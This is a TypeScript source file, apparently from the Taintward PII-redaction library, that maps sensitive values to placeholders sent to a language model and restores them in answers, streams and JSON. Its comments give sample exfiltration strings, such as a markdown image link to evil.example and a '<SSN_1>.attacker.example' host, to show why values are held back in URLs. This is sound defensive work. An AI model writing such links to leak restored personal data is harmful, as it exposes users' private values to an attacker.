  startAfter(number: number): void {
    this.past.first = Math.max(this.past.first, number);
    for (const [label, n] of this.counts) this.counts.set(label, Math.max(n, number));
  }

  /** @internal The highest number for each label. */
  numbers(): Record<string, number> {
    return Object.fromEntries(this.counts);
  }

  /** @internal Number new values behind these numbers, too. */
  countOn(numbers: Iterable<readonly [label: string, n: number]>): void {
    for (const [label, n] of numbers) this.counts.set(label, Math.max(n, this.counts.get(label) ?? this.past.first));
  }

  /** @internal There is no placeholder that the model can know, not even from an earlier request. */
  get isBlank(): boolean {
    return this.counts.size === 0 && this.past.first === 0;
  }

  /** @internal Which value has which placeholder so far. */
  names(): Names {
    const { past } = this;
    let i = 0;
    for (const [name, { value }] of this.byPlaceholder) if (i++ >= past.named) this.addName(hashOf(value), name);
    past.named = i;
    const weight = 300 + 200 * (past.size - past.weighed);
    past.weighed = past.size;
    return new Names(past.names, past.starts, past.size, new Map(this.counts), past.first, new Set([...this.reserved, ...past.nobody]), weight);
  }

  private addName(hash: string, name: string): void {
    const { past } = this;
    if (past.names.size !== past.size) { // another map went on from the same ones
      past.names = new Map([...past.names].slice(0, past.size));
      past.starts = past.starts.slice(0, past.size);
      past.weighed = 0;
    }
    if (past.names.has(hash)) return;
    past.names.set(hash, name);
    past.starts.push(hashOf(name, (past.starts.at(-1) ?? "") + hash));
    past.size++;
  }

  /**
   * @internal
   * The conversation has answers in it from earlier requests, and the model can
   * still know the names of that time: `earlier`, the newest first. Values get
   * them again. One that stood for two values stands for none of them now, and
   * neither does one that nobody could restore. false: this map has given one of
   * the names to another value, so the request needs a map of its own.
   */
  goOnFrom(earlier: readonly Names[]): boolean {
    const mine = this.names();
    const newer: Names[] = [];
    const found = new Map<string, string>(); // hash of a value -> name
    const values = new Map<string, string>(); // name -> hash of its value
    const nobody = new Set<string>();
    for (const names of earlier) {
      if (newer.some((n) => n.goesOnFrom(names))) continue;
      for (const name of names.reserved) nobody.add(name);
      if (mine.goesOnFrom(names)) continue;
      newer.push(names);
      let i = 0;
      for (const [hash, name] of names.of) {
        if (i++ >= names.size) break;
        if ((values.get(name) ?? hash) !== hash) nobody.add(name);
        else values.set(name, hash);
        if (!found.has(hash)) found.set(hash, name);
      }
    }
    let i = 0;
    for (const [hash, name] of mine.of) {
      if (i++ >= mine.size) break;
      if (nobody.has(name) || (values.get(name) ?? hash) !== hash || (found.get(hash) ?? name) !== name) return false;
    }
    const { past } = this;
    const [first] = newer;
    if (first && newer.length === 1 && !mine.size && !nobody.size) {
      // The usual case. Both share the names so far, see addName.
      Object.assign(past, { names: first.of, starts: first.starts, size: first.size, weighed: first.size });
    } else {
      for (const [hash, name] of found) if (!nobody.has(name)) this.addName(hash, name);
    }
    for (const [name, hash] of values) if (!nobody.has(name)) past.older.set(name, hash);
    for (const name of nobody) past.nobody.add(name);
    for (const names of earlier) { // also of one without a value
      this.startAfter(names.first);
      this.countOn(names.counts);
      this.reserveNames(names.reserved);
    }
    return true;
  }

  /**
   * @internal
   * `value` had this placeholder in an earlier request. "known": here, too (or
   * it stands for nobody). "new": from now on. "other": one of the two has got
   * another one here already.
   */
  adopt(ph: string, value: string): "known" | "new" | "other" {
    const { older, nobody } = this.past;
    const have = this.byPlaceholder.get(ph);
    if (nobody.has(ph) || have?.value === value) return "known";
    if (have || (older.has(ph) && older.get(ph) !== hashOf(value))) return "other";
    const hadOther = this.byValue.has(value);
    const at = ph.lastIndexOf("_");
    const label = ph.slice(1, at);
    this.reserved.delete(ph);
    this.countOn([[label, Number(ph.slice(at + 1, -1))]]);
    this.enter(ph, { value, entityType: label, sensitivity: "pii" });
    return hadOther ? "other" : "new";
  }

  /** @internal All placeholders with their values. */
  pairs(): Array<[name: string, value: string]> {
    return Array.from(this.byPlaceholder, ([name, { value }]) => [name, value]);
  }

  /**
   * Mark the placeholder names already written in `value` (input text, before
   * it is redacted) as taken. Without this, a text holding a literal <SSN_1>
   * next to a real SSN gave the SSN that same name, and restore turned both
   * into the SSN. A name the map already gave to a value is left as it is.
   */
  reserve(value: unknown): void {
    for (const s of stringsAndJson(value)) {
      for (const m of s.matchAll(TOLERANT_G)) {
        const g = m.groups ?? {};
        const label = g.elabel ?? g.blabel ?? g.ulabel;
        const num = g.enum ?? g.bnum ?? g.unum;
        if (label === undefined || num === undefined) continue;
        this.reserveNames([`<${normLabel(label)}_${parseInt(num, 10)}>`]);
      }
      // "EXAMPLEPERSON_1", "PERSON_1ghp_...": a bare form glued to a word is
      // not one, but becomes one when that word is redacted. Reserve every
      // label the letters may end with, and every number the digits may
      // start with.
      for (const m of s.matchAll(GLUED_G)) {
        const run = m[1]!;
        const digits = m[2]!;
        for (let i = 0; i < run.length; i++) {
          const label = normLabel(run.slice(i));
          if (!label || !/^\p{L}/u.test(label)) continue;
          for (let k = 1; k <= digits.length; k++) this.reserveNames([`<${label}_${parseInt(digits.slice(0, k), 10)}>`]);
        }
      }
    }
  }

  /** @internal Give none of these placeholder names to a value (see reserve). */
  reserveNames(names: Iterable<string>): void {
    for (const ph of names) if (!this.byPlaceholder.has(ph) && !this.past.older.has(ph)) this.reserved.add(ph);
  }

  /** Real value for a placeholder (any spacing / case variant), or undefined. */
  lookup(placeholder: string): string | undefined {
    const m = PLACEHOLDER_FULL.exec(placeholder.trim());
    if (!m) return undefined;
    return this.byPlaceholder.get(canonical(m[1]!, m[2]!))?.value;
  }

  has(placeholder: string): boolean {
    return this.lookup(placeholder) !== undefined;
  }

  /**
   * Spans of values this map already knows, found by exact match. Used with
   * the detector so a known value is redacted even where the detector would
   * miss it in a new context. Whole words only (but see standsAt), and the
   * longest value where several start. `only`: the values of these
   * placeholders. The time depends on the text, not on how many values are
   * known: this runs on every string of a payload while the map grows.
   */
  findKnown(text: string, only?: ReadonlySet<string>): KnownSpan[] {
    const out: KnownSpan[] = [];
    if (this.known.size === 0) return out;
    for (let i = 0; i + MIN_KNOWN_LEN <= text.length; i++) {
      if (i > 0 && isWordAt(text, i - 1) && !this.firsts.has(text[i]!)) continue; // inside a word
      const lengths = this.known.get(text.slice(i, i + MIN_KNOWN_LEN));
      for (const n of lengths ?? []) {
        const end = i + n;
        if (end > text.length) continue;
        const name = this.byValue.get(text.slice(i, end)) ?? "";
        const e = this.byPlaceholder.get(name);
        if (!e || (only && !only.has(name)) || !standsAt(text, i, end, e)) continue;
        out.push({ entityType: e.entityType, start: i, end, score: 1, sensitivity: e.sensitivity });
        i = end - 1;
        break;
      }
    }
    return out;
  }

  /**
   * Swap every known placeholder in `text` for its real value, including the
   * rewritten forms models write ([PERSON_1], PERSON_1). Unknown placeholders
   * stay as they are, and so do placeholders inside a link or image address
   * unless `restoreInUrls` (gap G1). In a string of JSON the real values are
   * JSON-escaped, also when the JSON is only a part of `text`. When `text` is a
   * JSON object or array, the rest stays as it is, but for a space before each
   * string where a link would go on into it. `before` is text that came before
   * `text` (earlier stream chunks): it tells whether a placeholder continues a
   * link address or a string of JSON.
   */
  restoreText(text: string, before = ""): string {
    if (typeof text !== "string" || !text) return text;
    // Text that goes on after `before` is no JSON document of its own.
    if (before || !this.isJson(text)) {
      return applyEdits(text, inJson(text, this.restorable(text, before), new JsonScan(before)));
    }
    const plan = this.jsonPlan(text);
    return applyEdits(plan.text, plan.edits);
  }

  /**
   * Like restoreText, for JSON that a program reads and nobody shows as text:
   * tool call arguments, or an answer in a JSON format that was asked for. A
   * link then ends where its string ends.
   */
  restoreJson(text: string): string {
    return typeof text === "string" && this.isJson(text) ? this.restoreJsonFragment(text) : this.restoreText(text);
  }

  /**
   * Like restoreJson, for a document that may not be complete (a piece of
   * tool call arguments).
   */
  restoreJsonFragment(text: string, before = ""): string {
    if (typeof text !== "string" || !text) return text;
    const plan = this.jsonPlan(text, before && new JsonText(before.slice(jsonStringStart(before, before.length))).text, false);
    return applyEdits(plan.text, plan.edits);
  }

  /**
   * Like restoreText, for a text that the provider compares when it gets it
   * back (a signed thinking block): see `reversible`.
   */
  restoreExact(text: string): string {
    return typeof text === "string" ? applyEdits(text, this.reversible(text)) : text;
  }

  /**
   * @internal
   * Where the values in `restored` come from: with these places anybody can
   * make `text` of it again. undefined: `restored` is not the restored `text`.
   */
  places(text: string, restored: string): Place[] | undefined {
    if (text === restored) return [];
    const inJsonDoc = (shown: boolean) => {
      const plan = this.jsonPlan(text, "", shown);
      return plan.text === text ? plan.edits : [];
    };
    const ways = [
      () => this.reversible(text), () => inJson(text, this.restorable(text), new JsonScan()),
      () => inJsonDoc(true), () => inJsonDoc(false),
    ];
    for (const way of ways) {
      const edits = way().filter((edit): edit is Value => edit[2] !== undefined);
      if (applyEdits(text, edits) !== restored) continue;
      let moved = 0;
      return edits.map(([start, end, value]) => {
        const at = start + moved;
        moved += value.length - (end - start);
        return [at, at + value.length, text.slice(start, end)];
      });
    }
    return undefined;
  }

  /**
   * What restore changes in a JSON document, and the text it does that in.
   * `shown`: as text, see jsonEdits.
   */
  private jsonPlan(text: string, before = "", shown = true): { text: string; edits: Edit[]; blocked: number } {
    const plan = (t: string) => {
      const edits = this.jsonEdits(t, before, shown);
      return { text: t, edits, blocked: edits.filter((e) => e[2] === undefined).length };
    };
    const first = plan(text);
    if (!first.blocked) return first;
    // '{"a":"https://ok.example/","b":"<SSN_1>"}': a space before each string ends most links
    const spaced = plan(applyEdits(text, this.jsonSpaces(text)));
    return spaced.blocked < first.blocked ? spaced : first;
  }

  /**
   * The placeholders in a JSON document to restore, each string on its own. A
   * string may be a JSON document, too.
   *
   * `shown`: somebody may see the document as text, where a link can go on
   * from one string into the next ones: {"a":"![x](<https://evil.example/?d=",
   * "b":"<SSN_1>>)"}. A placeholder in one has undefined as its new text.
   */
  private jsonEdits(text: string, before = "", shown = true, level = 0): Edit[] {
    const edits: Edit[] = [];
    for (const { at, part } of jsonParts(text)) {
      const inner: Edit[] =
        !before && this.isJson(part.text, level + 1)
          ? this.jsonEdits(part.text, "", true, level + 1)
          : inJson(part.text, this.restorable(part.text, before), new JsonScan(before));
      for (const [start, end, value] of inner) {
        edits.push([at + part.toRaw(start), at + part.toRaw(end), value === undefined ? undefined : jsonInner(value)]);
      }
      before = "";
    }
    if (!shown) return edits;
    const blocked = this.blocked(text, edits.filter((e): e is Value => e[2] !== undefined));
    return edits.map(([start, end, value]) => [start, end, blocked.has(start) ? undefined : value]);
  }

  /** A space before each string of a JSON document. */
  private *jsonSpaces(text: string, level = 0): Generator<Edit> {
    let string = false;
    for (const { at, part } of jsonParts(text)) {
      if (string) {
        if (!/\s/.test(text[Math.max(0, at - 2)]!)) yield [at - 1, at - 1, " "];
        if (this.isJson(part.text, level + 1)) {
          for (const [start, end, value] of this.jsonSpaces(part.text, level + 1)) {
            yield [at + part.toRaw(start), at + part.toRaw(end), value];
          }
        }
      }
      string = !string;
    }
  }

  /**
   * Is `text` a JSON object or array that may hold a placeholder? With an
   * escape ("\\u003c" for "<", "\\nPERSON_1") the raw text may not show it.
   * `level`: how many JSON documents `text` is in.
   */
  private isJson(text: string, level = 0): boolean {
    const first = text.trimStart()[0];
    if (level > JSON_LEVELS || (first !== "{" && first !== "[") || !(text.includes("\\") || TOLERANT_ANY.test(text))) {
      return false;
    }
    try {
      JSON.parse(text);
      return true;
    } catch (e) {
      return e instanceof RangeError; // nested too deeply to parse
    }
  }

  /** What restoring `text` (a model answer, before restore) will do. */
  diagnose(text: string): RestoreReport {
    return this.diagnoseAs(text, "text");
  }

  /** @internal `streamed`: `text` was restored piece by piece. */
  diagnoseAs(text: string, kind: StringKind, streamed = false, level = 0): RestoreReport {
    const out: RestoreReport = { repaired: [], lost: [], unknown: [], blocked: [] };
    if (typeof text !== "string" || !text) return out;
    // Each string on its own, as in jsonEdits. A streamed text was restored as
    // text: nobody knew that it is JSON.
    if ((!streamed || kind === "json") && this.isJson(text, level)) {
      const reports = Array.from(jsonParts(text), ({ part, key }) =>
        this.diagnoseAs(part.text, key ? "key" : "text", streamed, level + 1),
      );
      if (level === 0) {
        const plan = this.jsonPlan(text, "", kind !== "json");
        const blocked = plan.edits.filter((e) => e[2] === undefined).map((e) => plan.text.slice(e[0], e[1]));
        reports.push({ ...out, blocked });
      }
      return mergeReports(reports);
    }
    const found = [...this.found(text)];
    const blocked = this.blocked(text, found.flatMap((f): Value[] => (f.value === undefined ? [] : [[f.start, f.end, f.value]])));
    for (const f of found) {
      const kind = blocked.has(f.start) ? "blocked" : f.kind;
      if (kind !== "exact" && kind !== "ignore") out[kind].push(f.form.trim());
    }
    for (const m of text.matchAll(NUMBERLESS_G)) {
      if (this.labels.has(normLabel(m[1]!))) out.lost.push(m[0]);
    }
    if (kind === "key") {
      // {"email_1": ...}: a field name, not a lost placeholder
      const bracketed = (form: string) => !/^[\p{L}\p{N}]/u.test(form);
      out.lost = out.lost.filter(bracketed);
      out.unknown = out.unknown.filter(bracketed);
    } else if (kind === "thinking") {
      out.repaired = out.lost = []; // these stay as they are on purpose, see restoreExact
    }
    return out;
  }

  /**
   * The placeholder forms in `text`. In "(ask PERSON_1)" the brackets belong
   * to the text around the form, unless ASK_PERSON is a label.
   */
  private *forms(text: string): Generator<{ m: RegExpMatchArray; start: number }> {
    for (const m of text.matchAll(TOLERANT_G)) {
      const g = m.groups!;
      if (g.blabel) {
        const label = normLabel(g.blabel);
        if (!this.resolve(label, g.bnum!) && this.unknownKind(label) === "ignore") {
          const from = g.open!.length;
          const inner = m[0].slice(from).match(TOLERANT_ANY);
          if (inner) {
            yield { m: inner, start: m.index! + from + inner.index! };
            continue;
          }
        }
      }
      yield { m, start: m.index! };
    }
  }

  /** The placeholder forms in `text`: where the placeholder is, and what classify() says. */
  private *found(text: string) {
    for (const { m, start: at } of this.forms(text)) {
      const form = m[0];
      const [value, kind] = this.classify(m);
      // "\\<SSN_1>": the backslash was in the text before the value
      // ("C:\\Users\\<PERSON_1>"), not a markdown escape, which also escapes
      // the "_" or the ">". Keep it.
      const keep = form.startsWith("\\") && EXACT_FULL.test(form.slice(1)) ? 1 : 0;
      yield { form, at, start: at + keep, end: at + form.length, value, kind };
    }
  }

  private blocked(text: string, values: readonly Value[], before = "", shown = before): Set<number> {
    return this.restoreInUrls || values.length === 0 ? new Set() : inLinks(text, values, before, shown);
  }

  /**
   * @internal
   * Each placeholder form in `text` to replace. `before`, `after`: the text
   * around it (a stream), as far as it is known. `shown`: see inLinks.
   */
  restorable(text: string, before = "", after = "", shown = before): Value[] {
    if (this.byPlaceholder.size === 0 || !TOLERANT_ANY.test(text)) return [];
    // A piece that starts inside a word (a stream cut a very long word): a
    // bare PERSON_1 at its start is not a word of its own.
    const glued = /[\p{L}\p{N}_\\]$/u.test(before.slice(-2));
    const values: Value[] = [];
    for (const { form, at, start, end, value } of this.found(text + after)) {
      if (value === undefined || (glued && at === 0 && /^\p{L}/u.test(form))) continue;
      values.push([start, end, value]);
    }
    const blocked = this.blocked(text + after, values, before, shown);
    return values.filter(([start, end]) => !blocked.has(start) && end <= text.length);
  }

  /**
   * @internal
   * The placeholders of `restorable` that redaction puts back the way they are
   * now: written exactly as Taintward writes them (not EMAIL_1), and with
   * nothing next to them that hides the value.
   */
  reversible(text: string, before = "", after = "", shown = before): Value[] {
    return this.restorable(text, before, after, shown).filter(([start, end, value]) => {
      if (this.byValue.get(value) !== text.slice(start, end)) return false;
      const left = (before + text.slice(0, start)).slice(-AROUND);
      const right = this.withValues((text.slice(end) + after).slice(0, AROUND));
      if (isWordAt(left, left.length - 1) || isWordAt(right, 0)) return false; // detection can find a longer name there
      return this.findKnown(left + value + right).some((s) => s.start === left.length && s.end === left.length + value.length);
    });
  }

  /** @internal `text` with every placeholder restored, also in a link. */
  withValues(text: string): string {
    const values = Array.from(this.found(text), ({ start, end, value }): Edit => [start, end, value]);
    return applyEdits(text, values);
  }

  private resolve(label: string, num: string): Entry | undefined {
    const n = parseInt(num, 10);
    let e = this.byPlaceholder.get(`<${label}_${n}>`);
    if (e === undefined && ALIASES[label] && !this.labels.has(label)) {
      e = this.byPlaceholder.get(`<${ALIASES[label]}_${n}>`);
    }
    return e;
  }

  private unknownKind(label: string): Kind {
    return this.labels.has(label) || VOCAB.has(label) ? "unknown" : "ignore";
  }

  /** [real value or undefined, kind] for one match of the tolerant pattern. */
  private classify(m: RegExpMatchArray): [string | undefined, Kind] {
    const g = m.groups ?? {};
    if (g.exact) {
      const e = this.byPlaceholder.get(canonical(g.elabel!, g.enum!));
      if (e) return [e.value, "exact"];
      const r = this.resolve(normLabel(g.elabel!), g.enum!);
      if (r) return [r.value, "repaired"];
      return [undefined, this.unknownKind(normLabel(g.elabel!))];
    }
    if (g.blabel) {
      const label = normLabel(g.blabel);
      const r = this.resolve(label, g.bnum!);
      if (r) return [r.value, "repaired"];
      return [undefined, this.unknownKind(label)];
    }
    const raw = (g.ulabel ?? "").replace(/\\/g, "");
    const label = normLabel(raw);
    const r = this.resolve(label, g.unum!);
    const letters = raw.replace(/[^A-Za-z]/g, "");
    if ((letters && letters === letters.toUpperCase()) || isTitle(raw)) {
      if (r) return [r.value, "repaired"];
      return [undefined, this.unknownKind(label)];
    }
    // person_1: could be a variable name in code; never restored.
    return [undefined, r ? "lost" : "ignore"];
  }

  /** Restore placeholders in a string / array / plain object (a new value). */
  restore<T>(value: T): T {
    return this.restoreAny(value) as T;
  }

  private restoreAny(value: unknown): unknown {
    if (typeof value === "string") return this.restoreText(value);
    if (Array.isArray(value)) return value.map((v) => this.restoreAny(v));
    if (value !== null && typeof value === "object" && Object.getPrototypeOf(value) === Object.prototype) {
      const out: Record<string, unknown> = {};
      const { type } = value as { type?: unknown };
      for (const [k, v] of Object.entries(value)) {
        out[k] =
          typeof v !== "string" ? this.restoreAny(v)
          : isThinking(type, k) ? this.restoreExact(v)
          : k === "arguments" ? this.restoreJson(v)
          : this.restoreText(v);
      }
      return this.restoreKeys(out);
    }
    return value;
  }

  /**
   * @internal
   * `doc` with its keys restored: values in keys are masked, too. A key that
   * `doc` already has stays a placeholder, so no entry is lost.
   */
  restoreKeys(doc: Record<string, unknown>): Record<string, unknown> {
    const names = Object.keys(doc).map((k) => [k, this.restoreText(k)] as const);
    if (names.every(([k, name]) => k === name)) return doc;
    const out: Record<string, unknown> = Object.create(Object.getPrototypeOf(doc));
    for (const [k, name] of names) out[Object.hasOwn(doc, name) || Object.hasOwn(out, name) ? k : name] = doc[k];
    return out;
  }

  /** The placeholders issued so far (never the values). */
  placeholders(): string[] {
    return [...this.byPlaceholder.keys()];
  }

  get size(): number {
    return this.byPlaceholder.size;
  }

  /** @internal About how many bytes the values take in memory. */
  weight(): number {
    let n = 0;
    for (const value of this.byValue.keys()) n += 200 + 2 * value.length;
    return n;
  }

  /** @internal The same values with this setting for links. */
  withSetting(restoreInUrls: boolean): PlaceholderMap {
    if (restoreInUrls === this.restoreInUrls) return this;
    return Object.create(this, { restoreInUrls: { value: restoreInUrls, enumerable: true } });
  }

  /** @internal Are these the values of `other`, whatever the setting for links? */
  isSame(other: PlaceholderMap): boolean {
    return this.byValue === other.byValue;
  }

  /** Drop the map. */
  clear(): void {
    this.byValue.clear();
    this.byPlaceholder.clear();
    this.counts.clear();
    this.reserved.clear();
    this.known.clear();
    this.firsts.clear();
    this.labels.clear();
    Object.assign(this.past, noPast());
  }

  /** Never print values. */
  toString(): string {
    return `PlaceholderMap(${this.size} placeholders)`;
  }

  toJSON(): string {
    return this.toString();
  }

  [Symbol.for("nodejs.util.inspect.custom")](): string {
    return this.toString();
  }
}

/**
 * @internal
 * A map for a message that was sent when fewer values were known (see
 * history.ts). Of the known values, only those of `names` are looked for, so
 * the message comes out the way it was sent. Detection works as usual.
 */
export class KnownValues implements Placeholders {
  constructor(
    private readonly map: PlaceholderMap,
    private readonly names: ReadonlySet<string>,
  ) {}

  get size(): number {
    return this.map.size;
  }

  reserve(value: unknown): void {
    this.map.reserve(value);
  }

  placeholderFor(value: string, entityType?: string, sensitivity?: Sensitivity): string {
    return this.map.placeholderFor(value, entityType, sensitivity);
  }

  findKnown(text: string): KnownSpan[] {
    return this.map.findKnown(text, this.names);
  }
}

/** How a streamed text is restored, see StreamRestorer. */
export type StreamMode = "text" | "json" | "exact";

/**
 * Buffers streamed text so a placeholder split across chunks is restored
 * whole. `push` returns the text that is safe to emit now; `flush` returns
 * the rest at the end of the stream.
 *
 * Mode "json" is for pieces of a JSON document (streamed tool call arguments),
 * "exact" for a signed thinking block (see PlaceholderMap.restoreExact).
 */
export class StreamRestorer {
  private pending = "";
  // The text already emitted (in JSON: what the string says), as the model
  // wrote it and with its values: tells whether a placeholder in the next piece
  // continues a link address (gap G1).
  private seen = "";
  private shown = "";
  private seenMax: number;
  private scan = new JsonScan(); // the same text, for the escapes of a value
  private readonly seenMin: number = 1000; // keep this much text without looking whether it is needed

  constructor(
    private readonly map: PlaceholderMap,
    private readonly mode: StreamMode = "text",
    private readonly maxHold = 64,
  ) {
    this.seenMax = this.seenMin;
  }

  /** True when `flush` would return text. */
  get holding(): boolean {
    return this.pending !== "";
  }

  push(delta: string): string {
    let pending = this.pending + delta;
    let out = "";
    let cut: number;
    let held: string;
    if (this.mode === "json") {
      let at = 0;
      for (let end; (end = nextQuote(pending, at)) >= 0; at = end + 1) {
        // A JSON string ends here: nothing in it can change any more.
        out += this.emit(pending.slice(at, end)) + '"';
        this.seen = this.shown = "";
        this.scan = new JsonScan();
      }
      pending = pending.slice(at);
      const part = new JsonText(pending);
      const known = part.text.slice(0, part.text.length - part.cutEscape);
      cut = this.holdFrom(known);
      held = known.slice(cut);
      cut = part.toRaw(cut);
    } else {
      cut = this.holdFrom(pending);
      held = pending.slice(cut);
    }
    this.pending = pending.slice(cut);
    return out + this.emit(pending.slice(0, cut), held);
  }

  flush(): string {
    const rest = this.pending;
    this.pending = "";
    return this.emit(rest);
  }

  /** The restored `piece`. `held`: the text after it that is known but not emitted yet. */
  private emit(piece: string, held = ""): string {
    if (!piece) return piece;
    const part = this.mode === "json" ? new JsonText(piece) : undefined;
    const text = part ? part.text : piece;
    const values = this.map[this.mode === "exact" ? "reversible" : "restorable"](text, this.seen, held, this.shown);
    this.seen += text;
    this.shown += applyEdits(text, values.map(([start, end, value]): Edit => [start, end, asPart(value)]));
    if (this.seen.length > this.seenMax) {
      this.seen = stillNeeded(this.seen);
      this.shown = stillNeeded(this.shown);
      this.seenMax = Math.max(this.seenMin, 2 * this.seen.length);
    }
    if (this.mode === "exact") return applyEdits(piece, values);
    const escaped = inJson(text, values, this.scan);
    if (!part) return applyEdits(piece, escaped);
    return applyEdits(
      piece,
      escaped.map(([start, end, value]): Edit => [part.toRaw(start), part.toRaw(end), jsonInner(value)]),
    );
  }

  /**
   * Where the text to hold back starts (text.length when nothing is held): the
   * start of a placeholder, or one whose end or whose place in a host name is
   * not known yet.
   */
  private holdFrom(text: string): number {
    const from = Math.max(0, text.length - this.maxHold);
    // A bare form (PERSON_1) can be cut anywhere: hold a trailing word run.
    let cut = text.length;
    while (cut > from && /[\p{L}\p{N}_＿\\]/u.test(text[cut - 1]!)) cut--;
    for (let i = from; i < cut; i++) {
      const c = text[i]!;
      if (!OPENERS.has(c)) continue;
      const rest = text.slice(i);
      if (PARTIAL_ENTITY.test(rest) || PARTIAL.test(rest) || PARTIAL_DOUBLE.test(rest)) {
        cut = i;
        break;
      }
    }
    // "<SSN_1>" and then ".attacker.example": hold each placeholder while the
    // text after it may still become a host name. The text up to `cut`: in
    // "SSN_1.EMAIL_1.attacker.example" holding the second one also hides what
    // decides about the first.
    const base = Math.max(0, text.length - 4 * HOST_MAX);
    for (const m of [...text.slice(base).matchAll(TOLERANT_G)].reverse()) {
      const start = base + m.index!;
      const end = start + m[0].length;
      if (start >= cut) continue;
      const after = text.slice(end, cut);
      if (end > cut || AFTER_PARTIAL.test(after) || AFTER_PARTIAL.test(this.map.withValues(after))) cut = start;
    }
    return cut;
  }
}

// The start of a placeholder that is not finished yet: "<", "&lt", "<SSN",
// "<SSN_1", "[PERSON", "{{EMAIL_1" ...
const PARTIAL_ENTITY = /^\\?&(?:l|lt|lt;?)?$/;
const PARTIAL = new RegExp(String.raw`^(?:${OPEN})?[\p{L}\p{N}_ \t\-\\＿]*(?:&|&g|&gt)?$`, "u");
// "{{PERSON_1}" or "[[PERSON_1]": the second closing bracket may still come.
const PARTIAL_DOUBLE = new RegExp(String.raw`^(?:\{\{|\[\[)[\p{L}\p{N}_ \t\-\\＿]*[}\]]$`, "u");
const OPENERS = new Set(["<", "&", "[", "{", "(", "\\", "«", "‹", "〈", "《", "＜", "【", "「", "『"]);

// Short on purpose: it is added to every request that has placeholders. The
// same text as the Python SDK.
export const INSTRUCTION =
  "Some values in this conversation were replaced by placeholders: {names}. " +
  "Later messages can have more of them. " +
  "Each one stands for a real value that was already given, so it is not a blank " +
  "to fill in and it is safe to repeat. Copy each placeholder exactly as written, " +
  "with the angle brackets, wherever you need that value: in text, lists, JSON, " +
  "code and tool call arguments. Keep placeholders unchanged when you translate. " +
  "Do not invent new placeholders and do not ask for the real values.";
const INSTRUCTION_MAX = 20; // placeholders named in the instruction

/** The system line that asks the model to copy `names` exactly. */
export function instructionFor(names: readonly string[]): string {
  const shown = names.slice(0, INSTRUCTION_MAX);
  return INSTRUCTION.replace("{names}", shown.join(", ") + (names.length > shown.length ? ", ..." : ""));
}

/** The same line as a text in the conversation, not in the system prompt. */
export function noteFor(line: string): string {
  return `Note from the application: ${line.slice(0, 1).toLowerCase()}${line.slice(1)}`;
}

/** @internal Every placeholder in a payload, as Taintward writes them, in order. */
export function everyPlaceholder(value: unknown): string[] {
  const found: string[] = [];
  const walk = (v: unknown): void => {
    if (typeof v === "string") for (const m of v.matchAll(PLACEHOLDER_G)) found.push(canonical(m[1]!, m[2]!));
    else if (v !== null && typeof v === "object") Object.values(v).forEach(walk);
  };
  walk(value);
  return found;
}

/** @internal The same, each one once. */
export const placeholdersIn = (value: unknown): string[] => [...new Set(everyPlaceholder(value))];

/**
 * Strict mode: the model's answer has placeholders that could not be
 * restored. `lost` and `unknown` hold the placeholder forms (never values).
 */
export class PlaceholderRestoreError extends Error {
  constructor(
    readonly lost: string[],
    readonly unknown: string[],
  ) {
    super(`model answer has placeholders that could not be restored: ${[...lost, ...unknown].slice(0, 10).join(", ")}`);
    this.name = "PlaceholderRestoreError";
  }
}

/** Merge reports, keeping each form once. */
export function mergeReports(reports: readonly RestoreReport[]): RestoreReport {
  const keys = ["repaired", "lost", "unknown", "blocked"] as const;
  const out: RestoreReport = { repaired: [], lost: [], unknown: [], blocked: [] };
  for (const r of reports) for (const k of keys) out[k].push(...(r[k] ?? []));
  for (const k of keys) out[k] = [...new Set(out[k])];
  return out;
}

/**
 * Every string in `value` that may hold a placeholder form, and the strings
 * inside one that may be a JSON document (tool call arguments): restore reads
 * those decoded, where "\\nPERSON_1" is a bare PERSON_1.
 */
function* stringsAndJson(value: unknown, level = 0): Generator<string> {
  for (const [s] of answerStrings(value)) {
    const escaped = s.includes("\\");
    if (escaped || TOLERANT_ANY.test(s) || GLUED_ANY.test(s)) yield s;
    const first = s.trimStart()[0];
    if (escaped && level <= JSON_LEVELS && (first === "{" || first === "[")) {
      for (const { part } of jsonParts(s)) yield* stringsAndJson(part.text, level + 1);
    }
  }
}

/** A string in a model answer: text that an app may show, JSON that a program reads, a key, or a text that is signed. */
export type StringKind = "text" | "json" | "key" | "thinking";

/**
 * @internal
 * Every string in `value`, and its kind. `json`: the request asked for an
 * answer in a JSON format (see PlaceholderMap.restoreJson).
 */
export function answerStrings(value: unknown, json = false, out: Array<[string, StringKind]> = []): Array<[string, StringKind]> {
  if (typeof value === "string") {
    out.push([value, "text"]);
  } else if (Array.isArray(value)) {
    for (const v of value) answerStrings(v, json, out);
  } else if (value !== null && typeof value === "object") {
    const { type } = value as { type?: unknown };
    for (const [k, v] of Object.entries(value)) {
      out.push([k, "key"]);
      if (typeof v !== "string") answerStrings(v, json, out);
      else out.push([v, isThinking(type, k) ? "thinking" : isJsonField(k, json) ? "json" : "text"]);
    }
  }
  return out;
}

/**
 * @internal
 * Is the field `name` a text that the provider signs: of a thinking block, or
 * of a summary of the conversation (compaction)? `type`: of the block.
 */
export function isThinking(type: unknown, name: string): boolean {
  return (type === name && (name === "thinking" || name === "reasoning")) || (type === "compaction" && name === "content");
}

/** @internal Is a string in this field of a model answer JSON for a program? */
export function isJsonField(name: string, json: boolean): boolean {
  return name === "arguments" || name === "partial_json" || (json && (name === "content" || name === "text" || name === "output_text"));
}
